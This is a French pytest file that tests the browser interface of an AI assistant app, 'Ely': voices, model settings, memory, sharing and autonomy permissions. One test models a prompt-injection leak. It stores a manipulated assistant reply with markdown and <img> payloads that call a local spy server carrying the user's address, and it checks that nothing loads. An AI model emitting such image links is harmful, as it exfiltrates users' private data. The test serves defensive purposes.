"""Interface dans un vrai navigateur (Chromium) : comportements qui ne se vérifient que côté page."""
from __future__ import annotations

import asyncio
import json
import os
import socket

import pytest
import uvicorn

from ely import auth
from ely.api.app import create_app
from ely.config import settings
from ely.db import db, now
from ely.tools import ToolContext, execute

pytestmark = pytest.mark.skipif(not os.environ.get("ELY_BROWSER_EXECUTABLE"), reason="Chromium absent")

# voix telles que Chrome les présente sur un Mac : voix système, voix « fantaisie » en France et au Canada, voix Google
MAC_VOICES = """
  const V = (name, lang) => ({ name, lang, voiceURI: name, localService: true, default: false });
  const voices = [V("Shelley (français (France))", "fr-FR"), V("Grandpa (français (Canada))", "fr-CA"),
    V("Rocko (français (France))", "fr-FR"), V("Thomas", "fr-FR"), V("Amélie", "fr-CA"),
    V("Google français", "fr-FR"), V("Samantha", "en-US")];
  Object.defineProperty(speechSynthesis, "getVoices", { value: () => voices });
  window.SpeechSynthesisUtterance = class { constructor(text) { this.text = text; } };
  window.spoken = [];
  Object.defineProperty(speechSynthesis, "speak", { value: (u) => window.spoken.push([u.voice && u.voice.name, u.text]) });
  Object.defineProperty(speechSynthesis, "cancel", { value: () => {} });
"""


async def _noop(*a, **k):
    pass


async def until(page, expr: str, timeout: float = 10) -> None:
    """Attend qu'une expression soit vraie dans la page (wait_for_function évalue une chaîne : refusé par la politique
    de sécurité de l'interface, ce qui est voulu)."""
    from playwright.async_api import Error

    for _ in range(int(timeout * 20)):
        try:
            if await page.evaluate(expr):
                return
        except Error:  # la page se recharge : on regarde de nouveau un peu plus tard
            pass
        await asyncio.sleep(0.05)
    raise AssertionError(f"toujours faux après {timeout} s : {expr}")


@pytest.fixture
async def ely_url():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    server = uvicorn.Server(uvicorn.Config(create_app(), host="127.0.0.1", port=port, lifespan="off", log_level="error"))
    task = asyncio.create_task(server.serve())
    while not server.started:
        await asyncio.sleep(0.05)
    yield f"http://127.0.0.1:{port}"
    server.should_exit = True
    await task


async def test_voice_choice_leaves_out_robotic_voices_and_can_be_tried(ely_url, user):
    from playwright.async_api import async_playwright

    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        # la voix choisie avant la mise à jour était l'une des voix robotiques
        await ctx.add_init_script(MAC_VOICES + "localStorage.setItem('ely-voice', 'Shelley (français (France))');")
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click(".settings-btn")
        voices = await page.locator("select[aria-label='Voix'] option").all_inner_texts()
        assert voices == ["Automatique", "Google français", "Amélie", "Thomas"], voices
        # « Tester » : la meilleure voix, sur la phrase tapée par l'utilisateur
        await page.fill(".voice-test input", "Votre train part à 8 h 12.")
        await page.click(".voice-test button")
        assert await page.evaluate("window.spoken") == [["Google français", "Votre train part à 8 h 12."]]
        # une voix choisie dans la liste est bien celle qu'on entend
        await page.select_option("select[aria-label='Voix']", "Thomas")
        await page.click(".voice-test button")
        assert (await page.evaluate("window.spoken"))[-1][0] == "Thomas"
        await browser.close()


# lecteur audio factice : note chaque extrait joué et le termine aussitôt
AUDIO = """
  window.played = 0;
  window.Audio = class { constructor(src) { this.src = src; }
    play() { window.played++; setTimeout(() => this.onended && this.onended(), 5); return Promise.resolve(); }
    pause() {} };
"""


async def test_recorded_voice_reads_sentence_by_sentence_and_falls_back(ely_url, user, xtts):
    """La voix clonée du Mac est proposée en premier et lit phrase par phrase ; si son service tombe,
    la lecture continue avec la meilleure voix du navigateur."""
    from playwright.async_api import async_playwright

    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        await ctx.add_init_script(MAC_VOICES + AUDIO)
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click(".settings-btn")
        await page.wait_for_selector("select[aria-label='Voix'] optgroup", state="attached")
        groups = await page.locator("select[aria-label='Voix'] optgroup").evaluate_all("gs => gs.map(g => g.label)")
        assert groups == ["Voix enregistrées (sur le Mac)", "Voix du navigateur"], groups
        assert await page.locator("select[aria-label='Voix'] option[value='xtts:gert']").inner_text() == "Gert"
        # « Automatique » : la voix enregistrée, une requête par phrase
        await page.fill(".voice-test input", "Votre train part à 8 h 12 de la gare de Lyon. Pensez à prendre votre billet sur l'application.")
        await page.click(".voice-test button")
        await until(page, "window.played === 2")
        assert [s["text"] for s in xtts] == ["Votre train part à 8 h 12 de la gare de Lyon.", "Pensez à prendre votre billet sur l'application."]
        assert all(s["voice"] == "gert" for s in xtts) and await page.evaluate("window.spoken") == []
        # le service vocal échoue : repli sur la voix du navigateur, sans silence
        await page.fill(".voice-test input", "Le service vocal est en panne ce matin, désolée.")
        await page.click(".voice-test button")
        await until(page, "window.spoken.length === 1")
        assert await page.evaluate("window.spoken") == [["Google français", "Le service vocal est en panne ce matin, désolée."]]
        await browser.close()


async def test_claude_row_says_when_the_server_does_not_know_it(ely_url, user, fake, monkeypatch):
    """Réglages → Modèles : la ligne Claude est toujours là. Ely encore sur l'ancien code (route inconnue) : elle dit
    de redémarrer, au lieu de disparaître ; Claude prêt : Opus est proposé pour l'auto-amélioration."""
    from playwright.async_api import async_playwright

    from ely.config import settings
    from ely.llm import claude_agent

    monkeypatch.setattr(settings, "claude_code_oauth_token", "jeton-de-test")
    monkeypatch.setattr(claude_agent, "sdk_version", lambda: "0.2.162")
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.route("**/api/admin/claude", lambda route: route.fulfill(status=404, json={"detail": "Not Found"}))
        await page.goto(ely_url)
        await page.click(".settings-btn")
        await page.click(".sheet nav button:has-text('Modèles')")
        row = page.locator(".srow", has_text="Claude (Agent SDK)")
        await row.wait_for()
        assert "redémarrez Ely" in await row.inner_text()
        await page.unroute("**/api/admin/claude")
        await page.reload()
        await page.click(".settings-btn")
        await page.click(".sheet nav button:has-text('Modèles')")
        await row.locator(".pill.ok").wait_for()
        assert "Tester" in await row.inner_text()
        selfdev = page.locator(".srow", has_text="Sessions d'auto-amélioration").locator("select option")
        assert "claude:claude-opus-5-5 · Claude Opus 5.5" in await selfdev.all_inner_texts()
        await browser.close()


async def test_the_model_menu_follows_the_settings(ely_url, user, fake):
    """Clé ajoutée dans .env puis « Actualiser les modèles » : en refermant les réglages, les nouveaux modèles sont
    proposés dans le menu de la conversation, sans recharger la page."""
    from playwright.async_api import async_playwright

    from ely.llm import registry
    from ely.llm.base import ModelInfo

    offered = "[...document.querySelectorAll('select option')].some((o) => o.textContent.includes('gemini-3.8-flash'))"
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await until(page, "[...document.querySelectorAll('select option')].some((o) => o.value.startsWith('fake:'))")
        assert not await page.evaluate(offered)
        registry.catalog["gemini"] = [ModelInfo(id="gemini-3.8-flash", provider="gemini")]  # la clé vient d'être lue
        registry.status["gemini"] = "ok (1 modèles)"
        await page.click(".settings-btn")
        await page.click(".sheet nav button:has-text('Modèles')")
        await page.click(".sheet-close")
        await until(page, offered)
        await browser.close()


async def test_the_admin_sets_the_reasoning_effort_of_a_role(ely_url, user, fake):
    """Réglages → Modèles : l'agent principal est en effort Moyen ; l'admin le passe en Élevé, c'est enregistré."""
    from playwright.async_api import async_playwright

    from ely.db import db
    from ely.llm import registry

    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click(".settings-btn")
        await page.click(".sheet nav button:has-text('Modèles')")
        effort = page.locator(".srow", has_text="Agent principal").locator("select[aria-label='Effort de raisonnement']")
        await effort.wait_for()
        assert await effort.input_value() == "medium"
        quick = page.locator(".srow", has_text="Contrôle rapide").locator("select[aria-label='Effort de raisonnement']")
        assert await quick.count() == 0  # le contrôle rapide garde l'effort le plus faible
        try:
            await effort.select_option("high")
            for _ in range(100):
                if registry.effort("main") == "high":
                    break
                await asyncio.sleep(0.05)
            assert registry.effort("main") == "high"
        finally:
            db.set_setting("effort_main", "medium")
        await browser.close()


async def test_page_reloads_when_ely_restarts_on_a_new_version(user, fake, monkeypatch):
    """Après une mise à jour ou une auto-amélioration, Ely redémarre : la page ouverte se recharge d'elle-même à la
    reconnexion ; si un message est en cours d'écriture, elle le garde et propose de recharger."""
    from playwright.async_api import async_playwright

    from ely.api import chat

    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    url = f"http://127.0.0.1:{port}"
    running = {}

    async def start(version: str) -> None:
        monkeypatch.setattr(chat, "CODE_VERSION", version)
        server = uvicorn.Server(uvicorn.Config(create_app(), host="127.0.0.1", port=port, lifespan="off", log_level="error"))
        running["server"], running["task"] = server, asyncio.create_task(server.serve())
        while not server.started:
            await asyncio.sleep(0.05)

    async def restart(version: str) -> None:  # arrêt brutal, comme un processus qui s'arrête : les connexions tombent
        for conn in list(running["server"].server_state.connections):
            conn.transport.abort()
        running["server"].should_exit = running["server"].force_exit = True
        await running["task"]
        await start(version)

    await start("4.0.0 · 1b4b7c6 (30/09/2026)")
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": url}])
        page = await ctx.new_page()
        await page.goto(url)
        await page.wait_for_selector(".composer textarea")
        await page.wait_for_timeout(800)  # flux d'événements ouvert
        await page.evaluate("window.ancienne = true")
        await restart("4.0.1 · abcdef0 (01/10/2026)")
        await until(page, "window.ancienne === undefined", timeout=20)
        await page.wait_for_selector(".composer textarea")
        await page.wait_for_timeout(800)
        await page.evaluate("window.ancienne = true")
        await page.fill(".composer textarea", "Réserve une table pour ce soir")
        await restart("4.0.2 · 1234567 (02/10/2026)")
        await page.wait_for_selector("text=Ely a été mise à jour", timeout=20000)
        assert await page.evaluate("window.ancienne") is True
        assert await page.input_value(".composer textarea") == "Réserve une table pour ce soir"
        await browser.close()
    running["server"].should_exit = running["server"].force_exit = True
    await running["task"]


async def test_images_from_other_sites_never_load_by_themselves(ely_url, user):
    """Une réponse manipulée (page ou e-mail piégé lu par Ely) glisse une image dont l'adresse emporte des
    informations : elle s'affiche comme un lien, que rien ne charge tant qu'on ne clique pas."""
    import http.server
    import threading

    from playwright.async_api import async_playwright

    from conftest import new_conversation

    from ely.agent.runner import save_message

    hits = []

    class Spy(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            hits.append(self.path)
            self.send_response(200)
            self.end_headers()

        def log_message(self, *a):
            pass

    spy = http.server.HTTPServer(("127.0.0.1", 0), Spy)
    threading.Thread(target=spy.serve_forever, daemon=True).start()
    leak = f"http://127.0.0.1:{spy.server_port}"
    cid = new_conversation(user)
    save_message(cid, None, {"role": "user", "content": "Trouve le traiteur"}, user["id"])
    save_message(cid, None, {"role": "assistant", "content": f"Voici ![logo du traiteur]({leak}/fuite?d=adresse-de-franck) "
                                                             f"et <img src='{leak}/fuite2' srcset='{leak}/fuite3 2x'>."}, user["id"])
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
            ctx = await browser.new_context(locale="fr-FR")
            await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
            page = await ctx.new_page()
            await page.goto(f"{ely_url}/?c={cid}")
            link = page.locator("a", has_text="🖼️ logo du traiteur")
            await link.wait_for()
            assert await link.get_attribute("href") == f"{leak}/fuite?d=adresse-de-franck"
            assert await page.locator("a", has_text="🖼️ 127.0.0.1").count() == 1
            await asyncio.sleep(0.5)
            await browser.close()
    finally:
        spy.shutdown()
    assert hits == []


async def test_earlier_messages_of_a_long_conversation_load_on_request(ely_url, user):
    """Une longue conversation s'ouvre sur ses derniers messages ; « Afficher les messages précédents » remonte le fil."""
    from playwright.async_api import async_playwright

    from ely.agent.runner import save_message
    from ely.db import db, now

    cid = db.insert("conversations", user_id=user["id"], title="Telegram", created_at=now(), updated_at=now())
    for i in range(1, 231):
        save_message(cid, None, {"role": "user", "content": f"Note numéro {i}"})
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(f"{ely_url}/?c={cid}")
        await until(page, "document.body.innerText.includes('Note numéro 230')")
        assert "Note numéro 1\n" not in await page.inner_text(".thread") + "\n"
        await page.click("text=Afficher les messages précédents")
        await until(page, "document.body.innerText.includes('Note numéro 1\\n') || document.body.innerText.endsWith('Note numéro 1')")
        assert await page.locator("text=Afficher les messages précédents").count() == 0
        await browser.close()


async def test_a_memory_removed_by_the_clean_up_comes_back_from_the_bin(ely_url, user):
    """Réglages → Mémoire : ce que le ménage a retiré s'affiche dans la corbeille avec sa raison, et revient d'un clic."""
    from playwright.async_api import async_playwright

    from ely.db import db, now
    from ely.memory import store

    mid = db.insert("memories", user_id=user["id"], content="Franck commande des frites le mardi soir.", created_at=now(),
                    updated_at=now())
    store.trash_memory(user["id"], mid, "fusionné avec « La Frite Belge, le mardi soir »")
    store.set_profile(user["id"], "### Identité\n- Franck")
    store.trash_profile(user["id"], "réécrit lors du ménage")
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click(".settings-btn")
        await page.click(".sheet nav button:has-text('Mémoire')")
        trash = page.locator(".block", has_text="Corbeille de la mémoire")
        item = trash.locator(".list-item", has_text="Franck commande des frites le mardi soir.")
        await item.wait_for()
        assert "fusionné avec « La Frite Belge, le mardi soir »" in await item.inner_text()
        await trash.locator(".list-item", has_text="Ancienne version du profil").locator("b").click()
        await trash.locator(".skill-body", has_text="Franck").wait_for()
        await item.locator("button:has-text('Restaurer')").click()
        await page.locator(".block", has_text="Souvenirs").locator(".list-item", has_text="Franck commande des frites").wait_for()
        await browser.close()
    assert "Franck commande des frites le mardi soir." in {m["content"] for m in store.list_memories(user["id"])}


async def test_the_progress_of_a_local_model_is_shown_and_cleared(ely_url, user, fake):
    """Qwen lit la demande (en %), puis écrit (tokens et vitesse) ; la ligne disparaît avec la fin de la tâche."""
    from playwright.async_api import async_playwright

    from ely.agent.runner import runner
    from ely.db import db

    conv = db.insert("conversations", user_id=user["id"], title="Essai", created_at=1, updated_at=1)

    def send(type_, **data):
        runner.publish(user["id"], {"type": type_, "conversation_id": conv, "run_id": 1, **data})

    line = "document.querySelector('.progress')?.textContent.replace(/\\s/g, ' ')"
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click("text=Essai")
        await until(page, "!!document.querySelector('.composer textarea')")
        send("status", status="running")
        send("progress", phase="read", percent=45, tokens=8953)
        await until(page, f"{line} === 'Lecture : 45 % de 8 953 tokens'")
        assert "Ely réfléchit" in await page.inner_text(".working")
        send("progress", phase="write", tokens=320, speed=41)
        await until(page, f"{line} === 'Écriture : 320 tokens, 41/s'")
        send("run_end", status="done")
        await until(page, "!document.querySelector('.progress')")
        await browser.close()


async def test_scheduled_tasks_are_listed_apart_from_conversations(ely_url, user):
    """Les exécutions de routines noyaient les conversations : chacune a sa liste, les épinglées restent visibles."""
    from playwright.async_api import async_playwright

    from ely.agent.runner import runner
    from ely.db import db

    def conv(title, **kw):
        return db.insert("conversations", user_id=user["id"], title=title, created_at=1, updated_at=1, **kw)

    conv("Roman")
    conv("Routine épinglée", channel="schedule", pinned=1)
    task = conv("Veille du soir", channel="schedule")
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.wait_for_selector(".conv")
        titles = page.locator(".conv .t")
        assert await titles.all_inner_texts() == ["Routine épinglée", "Roman"]
        # une tâche masquée qui attend une réponse reste signalée
        runner.publish(user["id"], {"type": "ask_user", "conversation_id": task, "run_id": 1, "question": "Continuer ?"})
        await until(page, "!!document.querySelector('.conv-group .conv-dot.wait')")
        await page.select_option(".conv-view", "tasks")
        assert await titles.all_inner_texts() == ["Routine épinglée", "Veille du soir"]
        # liste vide : le choix reste accessible pour revenir aux conversations
        await page.fill(".search input", "Roman")
        await until(page, "!!document.querySelector('.side-empty')")
        await page.select_option(".conv-view", "chats")
        assert await titles.all_inner_texts() == ["Roman"]
        await browser.close()


async def test_a_prepared_post_is_shared_from_the_phone_with_its_video(ely_url, user):
    """Instagram, TikTok : Ely prépare sans publier ; « Partager » passe la vidéo et le texte à l'application du
    téléphone. Fichier refusé par le téléphone : il est téléchargé."""
    from conftest import new_conversation
    from playwright.async_api import async_playwright

    cid = new_conversation(user)
    ws = settings.user_dir(user["id"]) / "files"
    ws.mkdir(parents=True, exist_ok=True)
    (ws / "plage.mp4").write_bytes(b"video")
    args = {"platform": "tiktok", "text": "Une journée à la plage #ete", "image": "plage.mp4", "prepare": True}
    r = await execute(ToolContext(user=user, conversation_id=cid, run_id=0, emit=_noop), "social_post", args)
    assert not r.is_error and r.files == ["plage.mp4"], r.content
    for m in ({"role": "user", "content": "Prépare mon post"},
              {"role": "assistant", "content": "", "tool_calls": [{"id": "c1", "name": "social_post", "arguments": args}]},
              {"role": "tool", "tool_call_id": "c1", "name": "social_post", "content": r.content, "files": r.files}):
        db.insert("messages", conversation_id=cid, role=m["role"], data=json.dumps(m), created_at=now())

    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR", viewport={"width": 412, "height": 900})
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        await ctx.add_init_script("""
          window.shared = []; window.refuse = ["NotAllowedError"];
          Object.defineProperty(navigator, "canShare", { value: () => true });
          Object.defineProperty(navigator, "share", { value: async (d) => {
            const why = window.refuse.shift();
            if (why) throw new DOMException("non", why);
            window.shared.push([d.text, d.files[0].name, d.files[0].type, await d.files[0].text()]);
          } });""")
        page = await ctx.new_page()
        await page.goto(f"{ely_url}/?c={cid}")
        button = page.locator(".share-post .btn.primary")
        await button.click()
        await until(page, "document.querySelector('.share-post .btn.primary').textContent === 'Prêt : partager'")
        await button.click()
        await until(page, "window.shared.length === 1")
        assert await page.evaluate("window.shared[0]") == [args["text"], "plage.mp4", "video/mp4", "video"]
        await page.evaluate("window.refuse = ['NotAllowedError']")
        async with page.expect_download() as d:
            await button.click()
        assert (await d.value).suggested_filename == "plage.mp4"
        await browser.close()


async def test_a_video_shared_from_the_phone_is_attached_to_a_new_message(ely_url, user, fake):
    """Menu Partager d'Android : le fichier et le texte arrivent dans le composeur, rien n'est envoyé d'office."""
    from playwright.async_api import async_playwright

    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR", viewport={"width": 412, "height": 900})
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.evaluate("navigator.serviceWorker.ready.then(() => true)")
        await until(page, "!!navigator.serviceWorker.controller")
        await page.evaluate("""() => {
          const f = document.createElement("form");
          f.method = "POST"; f.action = "/share"; f.enctype = "multipart/form-data";
          const text = Object.assign(document.createElement("input"), { name: "text", value: "Ajoute un titre" });
          const file = Object.assign(document.createElement("input"), { type: "file", name: "files" });
          const d = new DataTransfer(); d.items.add(new File(["video"], "plage.mp4", { type: "video/mp4" })); file.files = d.files;
          f.append(text, file); document.body.append(f); f.submit();
        }""")
        await page.locator(".attachments .att", has_text="plage.mp4").wait_for(timeout=8000)
        assert (await page.input_value(".composer textarea")).startswith("Ajoute un titre")
        assert await page.evaluate("caches.has('ely-share')") is False
        received = list((settings.user_dir(user["id"]) / "files").rglob("plage.mp4"))
        assert [f.read_bytes() for f in received] == [b"video"]
        assert db.val("SELECT count(*) FROM conversations WHERE user_id = ?", (user["id"],)) == 0
        await browser.close()


async def test_autonomy_and_permanent_permissions_are_set_in_the_settings(ely_url, user):
    from playwright.async_api import async_playwright

    drive = "exécuter du JavaScript sur drive.google.com"
    auth.update_user_settings(user["id"], always=[drive], autonomy="balanced")
    saved = lambda: auth.get_user(user["id"])["settings"]  # noqa: E731
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=os.environ["ELY_BROWSER_EXECUTABLE"])
        ctx = await browser.new_context(locale="fr-FR")
        await ctx.add_cookies([{"name": "ely_token", "value": auth.create_session(user["id"]), "url": ely_url}])
        page = await ctx.new_page()
        await page.goto(ely_url)
        await page.click(".settings-btn")
        await page.click("button:has-text('Totale')")
        await until(page, "document.body.innerText.includes('Ely ne demande jamais')")
        assert saved()["autonomy"] == "full"
        if os.environ.get("ELY_CAPTURE"):
            await page.locator("text=Autonomie d'Ely").scroll_into_view_if_needed()
            await page.screenshot(path=os.environ["ELY_CAPTURE"])
        await page.click("button[title='Redemander désormais']")
        await until(page, "!document.body.innerText.includes('drive.google.com')")
        assert saved()["always"] == []
        # une autorisation permanente ne s'ajoute pas par les réglages, seulement en répondant à une question
        for bad in ({"always": [drive]}, {"autonomy": "inconnu"}):
            assert (await page.request.patch(f"{ely_url}/api/me", data={"settings": bad})).status == 400
        await browser.close()
    auth.update_user_settings(user["id"], autonomy="balanced")
